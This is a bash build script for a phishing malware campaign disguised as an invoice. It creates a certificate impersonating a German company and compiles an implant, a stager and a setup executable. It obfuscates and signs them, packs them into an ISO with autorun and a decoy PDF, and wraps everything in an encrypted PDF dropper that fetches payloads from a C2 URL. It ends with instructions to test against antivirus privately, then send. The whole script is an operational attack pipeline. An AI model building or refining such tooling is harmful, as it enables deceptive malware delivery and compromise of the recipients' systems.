#!/usr/bin/env bash
set -euo pipefail

# ---------------- edit ----------------
C2="https://cdn.example.com/s"      # no trailing slash
PDFPW="Acme-0412"                   # owner password; user password stays empty
COMPANY="Acme Industrial Supply GmbH"
OUT="Invoice_0412_signed.pdf"
# --------------------------------------

mkdir -p build stage

echo "[1/9] certificate"
if [ ! -f cert.pfx ]; then
  openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 730 -nodes \
    -subj "/C=DE/O=$COMPANY/CN=$COMPANY"
  openssl pkcs12 -export -out cert.pfx -inkey key.pem -in cert.pem -passout pass:$PDFPW
fi

echo "[2/9] sqlite"
if [ ! -f build/System.Data.SQLite.dll ]; then
  curl -sL -o build/sqlite.nupkg "https://www.nuget.org/api/v2/package/System.Data.SQLite.Core/1.0.119"
  mkdir -p build/sqlite
  unzip -o -q build/sqlite.nupkg -d build/sqlite
  find build/sqlite -name System.Data.SQLite.dll -exec cp {} build/ \;
  find build/sqlite -name SQLite.Interop.dll -path "*x64*" -exec cp {} build/ \;
fi

echo "[3/9] decoy"
python3 src/decoy.py build/decoy.pdf

echo "[4/9] compile"
CSC="csc /nologo /optimize"
ICON=""
[ -f app.ico ] && ICON="/win32icon:app.ico"
$CSC /target:exe /r:build/System.Data.SQLite.dll /out:build/implant.dll src/implant.cs
$CSC /target:exe /out:build/setup.exe src/setup.cs
$CSC /target:winexe /r:System.Management.dll $ICON \
  /resource:build/decoy.pdf,decoy.pdf /out:build/Invoice_2026.exe src/stager.cs

echo "[5/9] obfuscate"
ConfuserEx.CLI.exe -n src/build.crproj

echo "[6/9] sign"
# Windows: signtool sign /fd sha256 /tr http://timestamp.digicert.com /td sha256 /f cert.pfx /p $PDFPW FILE
for f in build/Invoice_2026.exe build/setup.exe; do
  osslsigncode sign -certs cert.pem -key key.pem -n "$COMPANY" \
    -i "$C2" -h sha256 -in $f -out $f.tmp
  mv $f.tmp $f
done

echo "[7/9] iso"
cp build/Invoice_2026.exe build/setup.exe build/SQLite.Interop.dll build/decoy.pdf stage/
mv stage/decoy.pdf stage/Invoice_2026.pdf
printf '[autorun]\nshellexecute=Invoice_2026.exe\n' > stage/autorun.inf
genisoimage -quiet -V "INVOICE_0412" -J -R -o build/invoice.iso stage/

echo "[8/9] pdf"
python3 src/pdf_dropper.py build/invoice.iso "Invoice_2026.iso" "$C2/invoice.bin" build/raw.pdf
qpdf --encrypt "" "$PDFPW" 256 --stream-data=compress -- build/raw.pdf build/enc.pdf
qpdf --certify build/enc.pdf -- "$OUT"

echo "[9/9] verify"
pdfid.py "$OUT" | grep -E "OpenAction|JavaScript|EmbeddedFiles|URI|RichMedia"
qpdf --show-encryption "$OUT" | head -3
ls -lh "$OUT"

cat <<EOF

  pdf      $OUT
  iso      build/invoice.iso   ->  $C2/invoice.bin
  implant  build/implant.dll   ->  $C2/p.bin
  setup    build/setup.exe     ->  $C2/setup.bin

  Upload, canary-test, VirusTotal private, then send.

EOF
